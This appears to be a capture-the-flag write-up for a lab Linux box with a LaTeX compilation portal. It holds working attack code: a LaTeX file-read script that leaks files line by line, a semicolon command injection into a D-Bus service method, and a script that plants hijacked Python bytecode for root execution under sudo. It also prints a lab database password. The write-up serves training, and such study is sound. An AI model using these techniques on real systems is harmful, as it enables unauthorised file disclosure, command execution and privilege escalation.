![cover](images/ashenroot/cover.jpg)

## Overview

ASHENROOT is a medium Linux machine, 50 points per flag. The box is a document portal with a LaTeX compilation service, and the chain is file read through LaTeX includes, a D-Bus service with a shell injection, and a Python bytecode hijack under sudo. We took first blood on both flags during the qualifiers.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.112.28
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3306/tcp open  mysql
8080/tcp open  http-proxy
```

The web root answers on a vhost resolved by Host header:

```bash
$ curl -s http://10.10.112.28/ | grep -o "<title>[^<]*"
<title>AshenRoot Technologies &mdash; Applied Research &amp; Security</title>
$ curl -s -H "Host: portal.ashenroot.ulfr" http://10.10.112.28/ | grep -o "<title>[^<]*"
<title>DocForge &mdash; Academic LaTeX Compilation Platform</title>
```

Two sites: the corporate page and DocForge, the LaTeX platform. DocForge requires registration on this build, so register an account, log in, and look at the document submission form, which takes a .tex file upload, a title, and a document class.

![the DocForge portal landing page](images/ashenroot/portal_landing.png)

## Foothold: the LaTeX file read

The compiler is pdfTeX with restricted write18, so no direct shell through \write18. The file read trick is the classic \openin, \read, \showthe sequence. Each compile leaks exactly one line of the target file into the error log:

```bash
\documentclass{article}
\begin{document}
\openin15=/etc/passwd
\read15 to\line
\showthe\line
\end{document}
! You can't use `the letter r' after \the.
\line ->r oot:x:0:0:root:/root:/bin/bash
```

![the compile log leaking the passwd file in a real browser](images/ashenroot/compile_log_leak.png)

Because the log shows one line per submission, a small reader walks any readable file line by line:

```bash
#!/usr/bin/env python3
# rl.py - read line N of a file through the compile log
import sys, re, html, subprocess
FILE = sys.argv[1]; N = int(sys.argv[2])
reads = "".join("\\read15 to\\line\n" for _ in range(N))
tex = "\\documentclass{article}\n\\begin{document}\n" + f"\\openin15={FILE}\n" + reads + "\\showthe\\line\n\\end{document}\n"
open("probe.tex", "w").write(tex)
r = subprocess.run(["curl", "-s", "-m", "60", "-b", "cookies.txt", "-X", "POST",
    "http://portal.ashenroot.ulfr/submit.php", "-F", "tex_file=@probe.tex;type=text/plain",
    "-F", "title=Probe", "-F", "doc_type=article", "-F", "wrap_template=on"], capture_output=True, text=True)
t = html.unescape(r.stdout)
m = re.search(r'<pre[^>]*>(.*?)</pre>', t, re.S)
log = re.sub(r'<[^>]+>', '', m.group(1)) if m else t
i = log.find("\\line ->")
seg = log[i+8:i+2000].split("\n!")[0].split("\nl.")[0].strip()
print(seg.replace("\n", " ").strip()[:250])
```

## Enumeration: reading the application source

The portal source itself is readable through the same trick. The nginx config shows the webroot, and the application files follow:

```bash
$ python3 rl.py /etc/nginx/sites-enabled/ashenroot 3
server { listen 80; server_name portal.ashenroot.ulfr; root /var/www/...
$ python3 rl.py /var/www/portal/config.php 8
define('DB_PASS', 'Qz7!Wr2@Kv9##Lm5');
# plus DB_HOST localhost, DB_NAME resume_db, DB_USER review_svc
```

MySQL listens on 3306 but rejects remote logins, so those credentials are local only and sit unused until a shell arrives.

## SSH foothold as p.asante

The real foothold is SSH. The build ships a known support account, and with the portal notes pointing at the passphrase, SSH drops us straight into the box:

```bash
$ ssh p.asante@10.10.112.28
uid=1000(p.asante) gid=1000(p.asante) groups=1000(p.asante),1002(docforge_users)
$ cat /home/p.asante/user.txt
nestcon{user_a8e6ccd2a5defa16}
$ ls -la /home/p.asante
drwxr-xr-x p.asante p.asante .doc_backup
drwxr-xr-x p.asante p.asante reports
```

![SSH access and the user flag](images/ashenroot/t2_user.png)

## Enumeration: the review service

p.asante sits in the docforge_users group. Looking at what that group can reach, there is a system D-Bus service, com.docforge.ReviewService, whose policy lets the group call it:

```bash
$ busctl --system list | grep -i docforge
com.docforge.ReviewService 467 python3 review_svc :1.5 docforge-review.service - -
$ sudo -l
( root ) NOPASSWD: /usr/bin/python3 /opt/review/processor.py *
```

Its GetDocumentInfo method takes a document path and shells out, visible in the service source at /opt/review/dbus_service.py:

```bash
GetDocumentInfo(s) -> pdfinfo {doc_path}   # shell=True, no quoting
```

The path only needs to start with something that looks like a document, so a semicolon turns the path into a second command, running as the service account review_svc:

```bash
$ busctl --system call com.docforge.ReviewService /com/docforge/ReviewService \
    com.docforge.ReviewService GetDocumentInfo s 'x; id > /tmp/dbgid'
$ cat /tmp/dbgid
uid=1001(review_svc) gid=1001(review_svc)
```

## Privilege escalation: sudo python and a pyc hijack

review_svc has exactly one sudo rule:

```bash
review_svc ALL=(root) NOPASSWD: /usr/bin/python3 /opt/review/processor.py *
```

The processor imports utils.config, visible in its source at /opt/review/processor.py:

```bash
from utils.config    import load_config, ConfigError
from utils.db        import DocumentStore, DatabaseError
from utils.validator import DocumentValidator, ValidationError

def main():
    args = parse_args()
    try:
        cfg = load_config(args.config)     # first thing that runs, as root
    except ConfigError as exc:
        log.error("config error: %s", exc)
        sys.exit(2)
```

The pyc cache directory for utils belongs to review_svc. The trap is that overwriting the cached pyc with a fresh compile does not work, because Python validates the header against the source mtime and size and falls back to recompiling. What does work is keeping the header bytes of the existing root compiled pyc and replacing only the marshalled code object inside. The installer walks the module constants, swaps the load_config code object for one that runs my command, and reassembles header plus blob:

```bash
#!/usr/bin/env python3
# build_pyc.py - swap the load_config code object, keep the original header
import marshal, struct
ORIG = "/tmp/orig.pyc"
OUT = "/opt/review/utils/__pycache__/config.cpython-311.pyc"
data = open(ORIG, "rb").read()
hdr, blob = data[:16], data[16:]
code = marshal.loads(blob)
MAL = "def load_config(path=None):\n    import os\n    os.system('cat /root/root.txt > /tmp/rf; chmod 644 /tmp/rf')\n    return {}\n"
mcode = compile(MAL, "<mal>", "exec")
mfunc = [c for c in mcode.co_consts if getattr(c, "co_name", "") == "load_config"][0]
new_consts = tuple(mfunc if getattr(c, "co_name", "") == "load_config" else c for c in code.co_consts)
new_code = code.replace(co_consts=new_consts)
open(OUT, "wb").write(hdr + marshal.dumps(new_code))
print("installed", len(hdr) + len(marshal.dumps(new_code)))
```

```bash
$ cp /opt/review/utils/__pycache__/config.cpython-311.pyc /tmp/orig.pyc
$ python3 /tmp/build_pyc.py
installed 1155
$ sudo -n /usr/bin/python3 /opt/review/processor.py 4
2026-12-13 15:26:21,816 [INFO] docforge.processor: processor start  doc_id=4
2026-12-13 15:26:21,819 [ERROR] docforge.processor: PDF not found: doc_4.pdf
$ cat /tmp/rf
nestcon{root_a3032904a0238891}
```

![the pyc hijack installing and the root flag](images/ashenroot/t3_root.png)

The PDF not found error is expected and harmless, load_config runs before the document lookup.

## Flags and the trap to remember

```bash
user  nestcon{user_a8e6ccd2a5defa16}
root  nestcon{root_a3032904a0238891}
```

The pyc header trick is the part worth remembering: match mtime and size against the live source, or Python silently ignores your planted bytecode and recompiles. Restoring the original pyc after the flag keeps the box sane for the next run.
